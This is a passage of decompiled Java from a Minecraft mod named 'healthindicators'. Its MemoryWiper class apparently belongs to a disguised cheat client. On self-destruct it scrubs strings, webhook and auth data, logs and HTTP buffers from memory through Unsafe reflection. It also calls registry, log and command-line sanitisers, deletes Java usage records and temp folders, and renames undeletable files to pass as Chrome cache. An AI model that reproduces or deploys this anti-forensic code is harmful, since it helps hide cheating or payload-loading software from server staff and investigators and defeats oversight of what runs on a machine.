package healthindicators.utils;

import healthindicators.injection.EncryptedPayloadLoader;
import healthindicators.module.ClientModule;
import healthindicators.module.ModuleManager;
import healthindicators.settings.Setting;
import healthindicators.ui.GuiInputHelper;
import healthindicators.ui.HudModule;
import healthindicators.ui.web.WebGuiServer;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.PrintStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.net.Socket;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.Provider;
import java.security.Security;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.Map.Entry;
import java.util.concurrent.atomic.AtomicBoolean;
import net.fabricmc.api.EnvType;
import net.fabricmc.api.Environment;
import net.minecraft.client.MinecraftClient;
import org.lwjgl.system.JNI;
import org.lwjgl.system.windows.WindowsLibrary;
import sun.misc.Unsafe;

@Environment(EnvType.CLIENT)
public class MemoryWiper {
   public static volatile boolean isDestructing = false;
   private static volatile Unsafe UNSAFE;
   private static volatile long STRING_VALUE_OFFSET = -1L;
   private static volatile long BAOS_BUF_OFFSET = -1L;
   private static volatile long SB_VALUE_OFFSET = -1L;
   private static volatile long pVirtualQuery = 0L;
   private static volatile long pReadProcessMemory = 0L;
   private static volatile long pWriteProcessMemory = 0L;
   private static final AtomicBoolean cleanupStarted = new AtomicBoolean();
   private static final Set<String> trackedStrings = Collections.synchronizedSet(Collections.newSetFromMap(new IdentityHashMap<>()));
   private static final String[] TARGET_PATTERNS_B64;

   public static void track(String var0) {
      if (var0 != null && !var0.isEmpty()) {
         trackedStrings.add(var0);
      }
   }

   public static void cleanAll() {
      if (cleanupStarted.compareAndSet(false, true)) {
         isDestructing = true;

         try {
            MinecraftClient var0;
            if ((var0 = MinecraftClient.getInstance()) != null) {
               String var1 = null;
               if (var0.player != null && var0.player.getGameProfile() != null) {
                  var1 = var0.player.getGameProfile().name();
               }

               if ((var1 == null || var1.isEmpty()) && var0.getSession() != null) {
                  var1 = var0.getSession().getUsername();
               }

               if (var1 != null && !var1.isEmpty()) {
                  System.setProperty("hi.player_ign", var1);
               }
            }
         } catch (Throwable var22) {
         }

         try {
            CloudConfigManager.wipe();
         } catch (Throwable var21) {
         }

         try {
            EncryptedPayloadLoader.wipeAll();
         } catch (Throwable var20) {
         }

         try {
            StringDecryptor.wipeAll();
         } catch (Throwable var19) {
         }

         try {
            wipeTrackedStrings(true);
         } catch (Throwable var18) {
         }

         try {
            wipeModulesAndSettings();
         } catch (Throwable var17) {
         }

         try {
            wipeAuthAndWebhookData();
         } catch (Throwable var16) {
         }

         try {
            wipeDebugLogs();
         } catch (Throwable var15) {
         }

         try {
            FriendManager.wipeAndClear();
         } catch (Throwable var14) {
         }

         try {
            wipeWebGuiServer();
         } catch (Throwable var13) {
         }

         try {
            wipeHudCaches();
         } catch (Throwable var12) {
         }

         try {
            cleanOracleJreUsage();
         } catch (Throwable var11) {
         }

         try {
            cleanTempFiles();
         } catch (Throwable var10) {
         }

         try {
            RegistryCleaner.cleanAll();
         } catch (Throwable var9) {
         }

         try {
            LogSanitizer.cleanLatestLog();
         } catch (Throwable var8) {
         }

         try {
            CmdLineSanitizer.wipeCommandLine();
         } catch (Throwable var7) {
         }

         try {
            System.gc();
         } catch (Throwable var6) {
         }

         try {
            wipeAllProcessMemory();
         } catch (Throwable var5) {
         }

         try {
            StringDecryptor.wipeAll();
         } catch (Throwable var4) {
         }

         try {
            wipeTrackedStrings(true);
         } catch (Throwable var3) {
         }

         heapScrub();

         try {
            System.gc();
         } catch (Throwable var2) {
         }
      }
   }

   public static void wipeTrackedStrings() {
      wipeTrackedStrings(false);
   }

   public static void wipeTrackedStrings(boolean var0) {
      synchronized (trackedStrings) {
         Iterator var2 = trackedStrings.iterator();

         while (var2.hasNext()) {
            String var3;
            if ((var3 = (String)var2.next()) != null) {
               wipeString(var3);
            }
         }

         if (var0) {
            trackedStrings.clear();
         }
      }
   }

   private static void wipeModulesAndSettings() {
      ModuleManager var0 = ModuleManager.INSTANCE;
      if (ModuleManager.INSTANCE != null) {
         List var14;
         if ((var14 = var0.getModules()) != null) {
            Iterator var15 = var14.iterator();

            while (var15.hasNext()) {
               ClientModule var1;
               if ((var1 = (ClientModule)var15.next()) != null) {
                  try {
                     var1.wipeModuleStrings();
                  } catch (Throwable var11) {
                  }

                  try {
                     for (Class var2 = var1.getClass(); var2 != null && var2 != Object.class; var2 = var2.getSuperclass()) {
                        Field[] var3;
                        int var4 = (var3 = var2.getDeclaredFields()).length;

                        for (int var5 = 0; var5 < var4; var5++) {
                           Field var6;
                           (var6 = var3[var5]).setAccessible(true);
                           Object var7;
                           if ((var7 = var6.get(var1)) instanceof String) {
                              wipeString((String)var7);
                           }
                        }
                     }
                  } catch (Exception var12) {
                  }

                  List var18;
                  if ((var18 = var1.getSettings()) != null) {
                     Iterator var19 = var18.iterator();

                     while (var19.hasNext()) {
                        Setting var20;
                        if ((var20 = (Setting)var19.next()) != null) {
                           try {
                              Field[] var21;
                              int var22 = (var21 = Setting.class.getDeclaredFields()).length;

                              for (int var23 = 0; var23 < var22; var23++) {
                                 Field var16;
                                 (var16 = var21[var23]).setAccessible(true);
                                 Object var17;
                                 if ((var17 = var16.get(var20)) instanceof String) {
                                    wipeString((String)var17);
                                 }
                              }
                           } catch (Exception var13) {
                           }
                        }
                     }
                  }
               }
            }

            try {
               HudModule.wipeAllHud();
            } catch (Throwable var10) {
            }

            try {
               GuiInputHelper.wipeAllClickGui();
            } catch (Throwable var9) {
            }

            try {
               wipeClickGuiScreen();
            } catch (Throwable var8) {
            }
         }
      }
   }

   private static void wipeClickGuiScreen() {
      try {
         Field[] var0;
         int var1 = (var0 = Class.forName("healthindicators.gui.StudioClickGuiScreen").getDeclaredFields()).length;

         for (int var2 = 0; var2 < var1; var2++) {
            Field var3;
            (var3 = var0[var2]).setAccessible(true);
            if (Modifier.isStatic(var3.getModifiers())) {
               try {
                  Object var4;
                  if ((var4 = var3.get(null)) instanceof String) {
                     wipeString((String)var4);
                  } else if (var4 instanceof List) {
                     Iterator<?> it4 = ((List<?>)var4).iterator();

                     while (it4.hasNext()) {
                        Object var5;
                        if ((var5 = it4.next()) instanceof String) {
                           wipeString((String)var5);
                        }
                     }
                  }

                  if (!var3.getType().isPrimitive()) {
                     var3.set(null, null);
                  }
               } catch (Throwable var6) {
               }
            }
         }
      } catch (Throwable var7) {
      }
   }

   // $VF: Could not properly define all variable types!
   // Please report this to the Vineflower issue tracker, at https://github.com/Vineflower/vineflower/issues with a copy of the class file (if you have the rights to distribute it!)
   public static void wipeServerInstance(Object var0) {
      if (var0 != null && UNSAFE != null) {
         try {
            Object var1 = null;
            Field[] var2;
            int var3 = (var2 = var0.getClass().getDeclaredFields()).length;

            for (int var4 = 0; var4 < var3; var4++) {
               Field var5;
               if (!Modifier.isStatic((var5 = var2[var4]).getModifiers()) && !var5.getType().isPrimitive()) {
                  try {
                     long var6 = UNSAFE.objectFieldOffset(var5);
                     Object obj5;
                     if ((obj5 = UNSAFE.getObject(var0, var6)) != null && obj5.getClass().getName().contains("ServerImpl")) {
                        var1 = obj5;
                        break;
                     }
                  } catch (Throwable var8) {
                  }
               }
            }

            if (var1 != null) {
               wipeServerImplInstance(var1);
            }
         } catch (Throwable var9) {
         }
      }
   }

   private static void wipeWebGuiServer() {
      WebGuiServer var0 = WebGuiServer.INSTANCE;
      if (WebGuiServer.INSTANCE != null) {
         try {
            wipeServerInstance(var0.getServer());
         } catch (Throwable var10) {
         }

         try {
            var0.shutdown();
         } catch (Throwable var9) {
         }

         try {
            Field[] var1;
            int var2 = (var1 = WebGuiServer.class.getDeclaredFields()).length;

            for (int var3 = 0; var3 < var2; var3++) {
               Field var4;
               if (!Modifier.isStatic((var4 = var1[var3]).getModifiers()) && !var4.getType().isPrimitive()) {
                  try {
                     long var5 = UNSAFE.objectFieldOffset(var4);
                     Object var11;
                     if ((var11 = UNSAFE.getObject(var0, var5)) instanceof String) {
                        wipeString((String)var11);
                     }
                  } catch (Throwable var7) {
                  }
               }
            }
         } catch (Throwable var8) {
         }
      }
   }

   private static void wipeServerImplInstance(Object var0) {
      if (var0 != null && UNSAFE != null) {
         try {
            for (Class var1 = var0.getClass(); var1 != null && var1 != Object.class; var1 = var1.getSuperclass()) {
               Field[] var2;
               int var3 = (var2 = var1.getDeclaredFields()).length;

               for (int var4 = 0; var4 < var3; var4++) {
                  Field var5;
                  if (!Modifier.isStatic((var5 = var2[var4]).getModifiers()) && !var5.getType().isPrimitive()) {
                     try {
                        long var6 = UNSAFE.objectFieldOffset(var5);
                        Object var12;
                        if ((var12 = UNSAFE.getObject(var0, var6)) instanceof Collection) {
                           Collection var14;
                           Iterator var16 = (var14 = (Collection)var12).iterator();

                           while (var16.hasNext()) {
                              Object var17;
                              if ((var17 = var16.next()) != null && var17.getClass().getName().contains("HttpConnection")) {
                                 wipeHttpServerConnection(var17);
                              }
                           }

                           try {
                              var14.clear();
                           } catch (Throwable var9) {
                           }
                        } else if (!(var12 instanceof Map)) {
                           if (var12 instanceof byte[]) {
                              Arrays.fill((byte[])var12, (byte)0);
                           } else if (var12 instanceof char[]) {
                              Arrays.fill((char[])var12, '\u0000');
                           }
                        } else {
                           Map var13;
                           Iterator var15 = (var13 = (Map)var12).entrySet().iterator();

                           while (var15.hasNext()) {
                              Entry var7;
                              if ((var7 = (Entry)var15.next()).getValue() != null && var7.getValue().getClass().getName().contains("HttpConnection")) {
                                 wipeHttpServerConnection(var7.getValue());
                              }
                           }

                           try {
                              var13.clear();
                           } catch (Throwable var8) {
                           }
                        }
                     } catch (Throwable var10) {
                     }
                  }
               }
            }
         } catch (Throwable var11) {
         }
      }
   }

   private static void wipeHttpServerConnection(Object var0) {
      if (var0 != null && UNSAFE != null) {
         try {
            for (Class var1 = var0.getClass(); var1 != null && var1 != Object.class; var1 = var1.getSuperclass()) {
               Field[] var2;
               int var3 = (var2 = var1.getDeclaredFields()).length;

               for (int var4 = 0; var4 < var3; var4++) {
                  Field var5;
                  if (!Modifier.isStatic((var5 = var2[var4]).getModifiers()) && !var5.getType().isPrimitive()) {
                     try {
                        long var6 = UNSAFE.objectFieldOffset(var5);
                        Object var14;
                        if ((var14 = UNSAFE.getObject(var0, var6)) instanceof byte[]) {
                           Arrays.fill((byte[])var14, (byte)0);
                        } else if (var14 instanceof char[]) {
                           Arrays.fill((char[])var14, '\u0000');
                        } else if (var14 instanceof Socket var15) {
                           try {
                              var15.setSoLinger(true, 0);
                           } catch (Throwable var11) {
                           }

                           try {
                              var15.close();
                           } catch (Throwable var10) {
                           }
                        } else if (var14 instanceof SocketChannel var16) {
                           try {
                              var16.socket().setSoLinger(true, 0);
                           } catch (Throwable var9) {
                           }

                           try {
                              var16.close();
                           } catch (Throwable var8) {
                           }
                        }
                     } catch (Throwable var12) {
                     }
                  }
               }
            }
         } catch (Throwable var13) {
         }
      }
   }

   private static void wipeHudCaches() {
      try {
         HudModule.wipeAllHud();
      } catch (Throwable var12) {
      }

      try {
         GuiInputHelper.wipeAllClickGui();
      } catch (Throwable var11) {
      }

      try {
         wipeClickGuiScreen();
      } catch (Throwable var10) {
      }

      try {
         Class var0 = Class.forName("healthindicators.ui.HudModule");
         Object var1 = null;

         try {
            Field var2;
            (var2 = var0.getDeclaredField("INSTANCE")).setAccessible(true);
            var1 = var2.get(null);
         } catch (Throwable var9) {
         }

         if (var1 != null) {
            try {
               Method var15;
               (var15 = var0.getDeclaredMethod("wipeCaches")).setAccessible(true);
               var15.invoke(var1);
            } catch (Throwable var8) {
            }
         }

         Field[] var16;
         int var14 = (var16 = var0.getDeclaredFields()).length;

         for (int var3 = 0; var3 < var14; var3++) {
            Field var4;
            (var4 = var16[var3]).setAccessible(true);
            Object var5;
            if ((var5 = Modifier.isStatic(var4.getModifiers()) ? null : var1) != null || Modifier.isStatic(var4.getModifiers())) {
               try {
                  Object var6;
                  if ((var6 = var4.get(var5)) instanceof String) {
                     wipeString((String)var6);
                     var4.set(var5, null);
                  } else if (var6 instanceof Map) {
                     ((Map)var6).clear();
                  }
               } catch (Throwable var7) {
               }
            }
         }
      } catch (Throwable var13) {
      }
   }

   private static void wipeLog4jBuffers() {
      try {
         Object var0;
         Map<?, ?> var0Map;
         if ((var0 = Class.forName("org.apache.logging.log4j.LogManager").getMethod("getContext", boolean.class).invoke(null, Boolean.FALSE)) != null
            && (var0 = var0.getClass().getMethod("getConfiguration").invoke(var0)) != null
            && (var0Map = (Map<?, ?>)var0.getClass().getMethod("getAppenders").invoke(var0)) != null) {
            Iterator<?> it0 = var0Map.values().iterator();

            while (it0.hasNext()) {
               Object var1;
               if ((var1 = it0.next()) != null) {
                  wipeObjectBuffersRecursive(var1, 3);
               }
            }
         }
      } catch (Throwable var2) {
      }
   }

   public static void heapScrub() {
      try {
         int[] var0;
         for (int var2 : var0 = new int[]{24, 32, 40, 48, 64, 80, 128}) {
            byte[][] var3 = new byte[1000][];

            for (int var4 = 0; var4 < 1000; var4++) {
               var3[var4] = new byte[var2];
            }
         }
      } catch (Throwable var5) {
      }
   }

   public static void wipeMinecraftFont() {
      try {
         MinecraftClient var0;
         if ((var0 = MinecraftClient.getInstance()) != null && var0.textRenderer != null && UNSAFE != null) {
            wipeObjectBuffersRecursive(var0.textRenderer, 6);
         }
      } catch (Throwable var1) {
      }
   }

   private static void wipeSystemOutBuffer() {
      try {
         PrintStream var0 = System.out;
         if (System.out == null) {
            return;
         }

         wipePrintStreamBuffers(var0);
      } catch (Throwable var2) {
      }

      try {
         PrintStream var3 = System.err;
         if (System.err != null) {
            wipePrintStreamBuffers(var3);
         }
      } catch (Throwable var1) {
      }
   }

   private static void wipePrintStreamBuffers(PrintStream var0) {
      wipeObjectBuffersRecursive(var0, 4);
   }

   private static void wipeObjectBuffersRecursive(Object var0, int var1) {
      wipeObjectBuffersRecursive(var0, var1, Collections.newSetFromMap(new IdentityHashMap<>()));
   }

   private static void wipeObjectBuffersRecursive(Object var0, int var1, Set<Object> var2) {
      if (var0 != null && var1 > 0 && UNSAFE != null) {
         if (!(var0 instanceof String) && !(var0 instanceof Class) && !(var0 instanceof ClassLoader) && !(var0 instanceof Enum)) {
            if (var2.add(var0)) {
               Class var3;
               String var4;
               if (!(var4 = (var3 = var0.getClass()).getName()).startsWith("sun.security.provider.")
                  && !var4.startsWith("sun.security.jca.")
                  && !var4.startsWith("javax.crypto.")
                  && !var4.startsWith("javax.security.")
                  && !var4.startsWith("java.lang.reflect.")
                  && !var4.startsWith("java.lang.invoke.")
                  && !var4.startsWith("java.lang.ref.")
                  && !var4.equals("java.lang.String")) {
                  while (var3 != null && var3 != Object.class) {
                     Field[] var12;
                     int var5 = (var12 = var3.getDeclaredFields()).length;

                     for (int var6 = 0; var6 < var5; var6++) {
                        Field var7;
                        if (!Modifier.isStatic((var7 = var12[var6]).getModifiers()) && !var7.getType().isPrimitive()) {
                           try {
                              long var9 = UNSAFE.objectFieldOffset(var7);
                              Object var8;
                              if ((var8 = UNSAFE.getObject(var0, var9)) instanceof byte[]) {
                                 Arrays.fill((byte[])var8, (byte)0);
                              } else if (var8 instanceof char[]) {
                                 Arrays.fill((char[])var8, '\u0000');
                              } else if (var8 instanceof ByteBuffer) {
                                 ByteBuffer var16;
                                 if (!(var16 = (ByteBuffer)var8).isReadOnly() && var16.hasArray()) {
                                    Arrays.fill(var16.array(), (byte)0);
                                 }
                              } else if (var8 instanceof Collection var19 && var1 > 1) {
                                 Object[] var15;
                                 int var18 = (var15 = var19.toArray()).length;

                                 for (int var22 = 0; var22 < var18; var22++) {
                                    Object var23;
                                    if ((var23 = var15[var22]) != null) {
                                       wipeObjectBuffersRecursive(var23, var1 - 1, var2);
                                    }
                                 }
                              } else if (var8 instanceof Map var20 && var1 > 1) {
                                 Object[] var14;
                                 int var17 = (var14 = var20.values().toArray()).length;

                                 for (int var21 = 0; var21 < var17; var21++) {
                                    Object var10;
                                    if ((var10 = var14[var21]) != null) {
                                       wipeObjectBuffersRecursive(var10, var1 - 1, var2);
                                    }
                                 }
                              } else {
                                 String var13;
                                 if (var8 != null
                                    && var1 > 1
                                    && !var7.getType().isArray()
                                    && !(var8 instanceof String)
                                    && !(var8 instanceof Class)
                                    && !(var8 instanceof ClassLoader)
                                    && !(var8 instanceof Enum)
                                    && !(var13 = var8.getClass().getName()).startsWith("sun.security.provider.")
                                    && !var13.startsWith("sun.security.jca.")
                                    && !var13.startsWith("javax.crypto.")
                                    && !var13.startsWith("javax.security.")
                                    && !var13.startsWith("java.lang.reflect.")
                                    && !var13.startsWith("java.lang.invoke.")
                                    && !var13.startsWith("java.lang.ref.")
                                    && !var13.equals("java.lang.String")
                                    && (
                                       var13.startsWith("net.minecraft.")
                                          || var13.startsWith("com.mojang.")
                                          || var13.startsWith("java.")
                                          || var13.startsWith("sun.")
                                          || var13.startsWith("javax.")
                                          || var13.startsWith("jdk.")
                                    )) {
                                    wipeObjectBuffersRecursive(var8, var1 - 1, var2);
                                 }
                              }
                           } catch (Throwable var11) {
                           }
                        }
                     }

                     var3 = var3.getSuperclass();
                  }
               }
            }
         }
      }
   }

   private static void wipeHttpServerBuffers() {
      try {
         Field[] var0;
         int var1 = (var0 = Class.forName("sun.net.httpserver.Timer").getDeclaredFields()).length;

         for (int var2 = 0; var2 < var1; var2++) {
            Field var3;
            if (Modifier.isStatic((var3 = var0[var2]).getModifiers())) {
               var3.setAccessible(true);

               try {
                  Object var6;
                  if ((var6 = var3.get(null)) instanceof List) {
                     ((List)var6).clear();
                  } else if (var6 instanceof Map) {
                     ((Map)var6).clear();
                  }
               } catch (Throwable var4) {
               }
            }
         }
      } catch (Throwable var5) {
      }
   }

   private static void wipeThreadLocals(Thread var0) {
      try {
         Field var1;
         (var1 = Thread.class.getDeclaredField("threadLocals")).setAccessible(true);
         Object var7;
         if ((var7 = var1.get(var0)) != null) {
            (var1 = var7.getClass().getDeclaredField("table")).setAccessible(true);
            if ((var7 = (Object[])var1.get(var7)) != null) {
               var1 = null;
               int var2 = ((Object[])var7).length;

               for (int var3 = 0; var3 < var2; var3++) {
                  Object var4;
                  if ((var4 = ((Object[])var7)[var3]) != null) {
                     try {
                        if (var1 == null) {
                           (var1 = var4.getClass().getDeclaredField("value")).setAccessible(true);
                        }

                        if ((var4 = var1.get(var4)) instanceof byte[]) {
                           if (((Object[])(var4 = (byte[])var4)).length >= 64) {
                              Arrays.fill((byte[])var4, (byte)0);
                           }
                        } else if (var4 instanceof char[] && ((Object[])(var4 = (char[])var4)).length >= 64) {
                           Arrays.fill((char[])var4, '\u0000');
                        }
                     } catch (Throwable var5) {
                     }
                  }
               }
            }
         }
      } catch (Throwable var6) {
      }
   }

   private static void wipeAuthAndWebhookData() {
      try {
         EnvConfigLoader.wipe();
      } catch (Throwable var1) {
      }

      try {
         wipeHttpClientBuffers();
      } catch (Exception var0) {
      }
   }

   public static void wipeHttpClientBuffers() {
      if (UNSAFE != null) {
         try {
            Field var0 = Class.forName("sun.net.www.http.HttpClient").getDeclaredField("kac");
            Object var1 = UNSAFE.staticFieldBase(var0);
            long var3 = UNSAFE.staticFieldOffset(var0);
            Object obj0;
            if ((obj0 = UNSAFE.getObject(var1, var3)) instanceof Map) {
               Map var7 = (Map)obj0;
               var1 = Collections.newSetFromMap(new IdentityHashMap());
               Iterator var2 = var7.values().iterator();

               while (var2.hasNext()) {
                  Object var9;
                  if ((var9 = var2.next()) instanceof Iterable) {
                     Iterator var10 = ((Iterable)var9).iterator();

                     while (var10.hasNext()) {
                        Object var4;
                        if ((var4 = var10.next()) != null) {
                           wipeObjectBuffersRecursive(var4, 8, (Set<Object>)var1);
                        }
                     }
                  } else if (var9 != null) {
                     wipeObjectBuffersRecursive(var9, 8, (Set<Object>)var1);
                  }
               }

               var7.clear();
            }
         } catch (Throwable var5) {
         }
      }
   }

   private static void wipeDebugLogs() {
      try {
         List var0;
         if ((var0 = ClientLogger.getLogs()) != null) {
            Iterator var3 = var0.iterator();

            while (var3.hasNext()) {
               wipeString((String)var3.next());
            }
         }

         ClientLogger.clear();
         Field var4;
         (var4 = ClientLogger.class.getDeclaredField("logs")).setAccessible(true);
         List var1;
         if ((var1 = (List)var4.get(null)) != null) {
            Iterator var5 = var1.iterator();

            while (var5.hasNext()) {
               wipeString((String)var5.next());
            }

            var1.clear();
         }
      } catch (Exception var2) {
      }
   }

   public static void cleanOracleJreUsage() {
      try {
         String var0;
         if ((var0 = System.getenv("ProgramData")) == null) {
            var0 = "C:\\ProgramData";
         }

         File var5;
         if ((var5 = new File(var0, "Oracle\\Java\\.oracle_jre_usage")).exists() && var5.isDirectory()) {
            File[] var1;
            if ((var1 = var5.listFiles()) != null) {
               int var2 = var1.length;

               for (int var3 = 0; var3 < var2; var3++) {
                  var1[var3].delete();
               }
            }

            var5.delete();
         }
      } catch (Exception var4) {
      }
   }

   public static void cleanTempFiles() {
      try {
         String var0;
         if ((var0 = System.getProperty("java.io.tmpdir")) == null) {
            var0 = System.getenv("TEMP");
         }

         if (var0 == null) {
            var0 = System.getenv("TMP");
         }

         if (var0 != null) {
            File var8;
            if ((var8 = new File(var0)).isDirectory()) {
               File[] var1;
               if ((
                     var1 = var8.listFiles(
                        var0x -> var0x.isFile() && var0x.getName().toLowerCase().startsWith("ski") && var0x.getName().toLowerCase().endsWith(".tmp")
                     )
                  )
                  != null) {
                  for (File var4 : var1) {
                     for (int var5 = 0; var5 < 5 && !var4.delete(); var5++) {
                        try {
                           Thread.sleep(100L);
                        } catch (InterruptedException var6) {
                        }
                     }
                  }
               }

               if ((
                     var1 = var8.listFiles(
                        var0x -> var0x.isDirectory()
                           && (var0x.getName().toLowerCase().startsWith("chrome-extension") || var0x.getName().toLowerCase().startsWith("chrome-browser"))
                     )
                  )
                  != null) {
                  File[] var10 = var1;
                  int var12 = var1.length;

                  for (int var14 = 0; var14 < var12; var14++) {
                     deleteOrMaskDirectory(var10[var14]);
                  }
               }

               File[] var11;
               if ((var11 = var8.listFiles(var0x -> var0x.isDirectory() && var0x.getName().toLowerCase().startsWith("imgui"))) != null) {
                  File[] var13 = var11;
                  int var15 = var11.length;

                  for (int var16 = 0; var16 < var15; var16++) {
                     deleteOrMaskDirectory(var13[var16]);
                  }
               }
            }
         }
      } catch (Exception var7) {
      }
   }

   private static void deleteOrMaskDirectory(File var0) {
      if (var0 != null && var0.exists()) {
         try {
            File[] var1;
            if ((var1 = var0.listFiles()) != null) {
               int var2 = var1.length;

               for (int var3 = 0; var3 < var2; var3++) {
                  File var4;
                  if ((var4 = var1[var3]).isDirectory()) {
                     deleteOrMaskDirectory(var4);
                  } else {
                     boolean var5 = false;

                     for (int var6 = 0; var6 < 3; var6++) {
                        if (var4.delete()) {
                           var5 = true;
                           break;
                        }

                        try {
                           Thread.sleep(50L);
                        } catch (InterruptedException var7) {
                        }
                     }

                     if (!var5) {
                        String var10 = "chrome_cache_" + Integer.toHexString(var4.getName().hashCode()) + ".tmp";
                        var4.renameTo(new File(var0, var10));
                     }
                  }
               }
            }

            if (!var0.delete()) {
               String var9 = "chrome-browser-" + Integer.toHexString(var0.getName().hashCode());
               var0.renameTo(new File(var0.getParentFile(), var9));
            }
         } catch (Exception var8) {
         }
      }
   }

   public static boolean isProtectedString(String var0) {
      if (var0 != null && !var0.isEmpty()) {
         if (var0.length() <= 3) {
            return true;
         } else if (var0.equals("true") || var0.equals("false") || var0.equals("null")) {
            return true;
         } else if (var0.equalsIgnoreCase("http")
            || var0.equalsIgnoreCase("https")
            || var0.equalsIgnoreCase("file")
            || var0.equalsIgnoreCase("jar")
            || var0.equalsIgnoreCase("data")
            || var0.equalsIgnoreCase("mailto")
            || var0.equalsIgnoreCase("ftp")
            || var0.equalsIgnoreCase("ws")
            || var0.equalsIgnoreCase("wss")) {
            return true;
         } else if (var0.equalsIgnoreCase("GET")
            || var0.equalsIgnoreCase("POST")
            || var0.equalsIgnoreCase("PUT")
            || var0.equalsIgnoreCase("DELETE")
            || var0.equalsIgnoreCase("HEAD")
            || var0.equalsIgnoreCase("OPTIONS")
            || var0.equalsIgnoreCase("CONNECT")
            || var0.equalsIgnoreCase("TRACE")) {
            return true;
         } else if (var0.equalsIgnoreCase("UTF-8")
            || var0.equalsIgnoreCase("US-ASCII")
            || var0.equalsIgnoreCase("ISO-8859-1")
            || var0.equalsIgnoreCase("Host")
            || var0.equalsIgnoreCase("Content-Type")
            || var0.equalsIgnoreCase("Accept")
            || var0.equalsIgnoreCase("Connection")
            || var0.equalsIgnoreCase("User-Agent")) {
            return true;
         } else if (var0.startsWith("SHA-")
            || var0.startsWith("Hmac")
            || var0.equals("MD5")
            || var0.equals("AES")
            || var0.equals("SUN")
            || var0.equals("SunJSSE")
            || var0.equals("SunEC")
            || var0.equals("SunJCE")) {
            return true;
         } else if (var0.startsWith("java.")
            || var0.startsWith("javax.")
            || var0.startsWith("sun.")
            || var0.startsWith("jdk.")
            || var0.startsWith("net.minecraft.")
            || var0.startsWith("com.mojang.")) {
            return true;
         } else if (!var0.startsWith("skid.")
            && !var0.startsWith("skid/")
            && !var0.startsWith("net/")
            && !var0.startsWith("net.fabricmc.")
            && !var0.startsWith("org.lwjgl.")
            && !var0.contains("$$Lambda")
            && !var0.endsWith(".class")) {
            try {
               String var1;
               if ((var1 = System.getProperty("hi.player_ign")) != null && !var1.isEmpty() && var1.equalsIgnoreCase(var0)) {
                  return true;
               }
            } catch (Throwable var4) {
            }

            try {
               MinecraftClient var5;
               if ((var5 = MinecraftClient.getInstance()) != null) {
                  String var2;
                  if (var5.player != null
                     && var5.player.getGameProfile() != null
                     && (var2 = var5.player.getGameProfile().name()) != null
                     && !var2.isEmpty()
                     && var2.equalsIgnoreCase(var0)) {
                     return true;
                  }

                  if (var5.getSession() != null && (var2 = var5.getSession().getUsername()) != null && !var2.isEmpty() && var2.equalsIgnoreCase(var0)) {
                     return true;
                  }
               }
            } catch (Throwable var3) {
            }

            return false;
         } else {
            return true;
         }
      } else {
         return true;
      }
   }

   public static void wipeString(String var0) {
      if (isDestructing) {
         wipeStringForce(var0);
      }
   }

   public static void wipeStringForce(String var0) {
      if (var0 != null && !isProtectedString(var0)) {
         if (UNSAFE != null && STRING_VALUE_OFFSET >= 0L) {
            try {
               Object var2;
               if ((var2 = UNSAFE.getObject(var0, STRING_VALUE_OFFSET)) instanceof byte[]) {
                  Arrays.fill((byte[])var2, (byte)0);
                  return;
               }

               if (var2 instanceof char[]) {
                  Arrays.fill((char[])var2, '\u0000');
               }

               return;
            } catch (Throwable var1) {
            }
         }
      }
   }

   public static void wipeStringBuilder(StringBuilder var0) {
      if (var0 != null) {
         if (UNSAFE != null && SB_VALUE_OFFSET >= 0L) {
            try {
               Object var1;
               if ((var1 = UNSAFE.getObject(var0, SB_VALUE_OFFSET)) instanceof byte[]) {
                  Arrays.fill((byte[])var1, (byte)0);
               } else if (var1 instanceof char[]) {
                  Arrays.fill((char[])var1, '\u0000');
               }
            } catch (Throwable var2) {
            }
         }

         var0.setLength(0);
      }
   }

   public static void wipeByteArrayOutputStream(ByteArrayOutputStream var0) {
      if (var0 != null) {
         if (UNSAFE != null && BAOS_BUF_OFFSET >= 0L) {
            try {
               Object var1;
               if ((var1 = UNSAFE.getObject(var0, BAOS_BUF_OFFSET)) instanceof byte[]) {
                  Arrays.fill((byte[])var1, (byte)0);
               }
            } catch (Throwable var2) {
            }
         }

         var0.reset();
      }
   }

   private static void wipeByteArrayField(Class<?> var0, String var1) {
      try {
         Field var3;
         (var3 = var0.getDeclaredField(var1)).setAccessible(true);
         byte[] var4;
         if ((var4 = (byte[])var3.get(null)) != null) {
            Arrays.fill(var4, (byte)0);
         }
      } catch (Exception var2) {
      }
   }

   public static void ensureSecurityProviders() {
      try {
         MessageDigest.getInstance("SHA-256");
      } catch (Throwable var6) {
         try {
            openJavaBasePackage("sun.security.jca");
            Class var0;
            Method var1;
            (var1 = (var0 = Class.forName("sun.security.jca.Providers")).getDeclaredMethod("getSunProvider")).setAccessible(true);
            Provider var9;
            if ((var9 = (Provider)var1.invoke(null)) != null) {
               Security.removeProvider("SUN");
               Security.insertProviderAt(var9, 1);
            }

            try {
               (var1 = var0.getDeclaredMethod("getFullProviderList")).setAccessible(true);
               if ((var1 = (Method)var1.invoke(null)) != null && UNSAFE != null) {
                  Field var7 = var0.getDeclaredField("providerList");
                  long var2 = UNSAFE.staticFieldOffset(var7);
                  Object var8 = UNSAFE.staticFieldBase(var7);
                  UNSAFE.putObject(var8, var2, var1);
               }
            } catch (Throwable var4) {
            }

            MessageDigest.getInstance("SHA-256");
         } catch (Throwable var5) {
         }
      }
   }

   private static void openJavaBasePackage(String var0) {
      if (UNSAFE != null) {
         try {
            Class var1 = Class.forName("java.lang.Module");
            Method var2;
            Object var3 = (var2 = Class.class.getMethod("getModule")).invoke(Object.class);
            Object var12 = var2.invoke(MemoryWiper.class);
            Method var11 = var1.getDeclaredMethod("implAddOpens", String.class, var1);
            long var6 = 12L;
            Field[] var4;
            int var5 = (var4 = Method.class.getSuperclass().getDeclaredFields()).length;

            for (int var8 = 0; var8 < var5; var8++) {
               Field var9;
               if ((var9 = var4[var8]).getName().equals("override")) {
                  var6 = UNSAFE.objectFieldOffset(var9);
                  break;
               }
            }

            UNSAFE.putBoolean(var11, var6, true);
            var11.invoke(var3, var0, var12);
         } catch (Throwable var10) {
         }
      }
   }

   public static void ensureMinecraftProtocols() {
      try {
         repairInternedString("http");
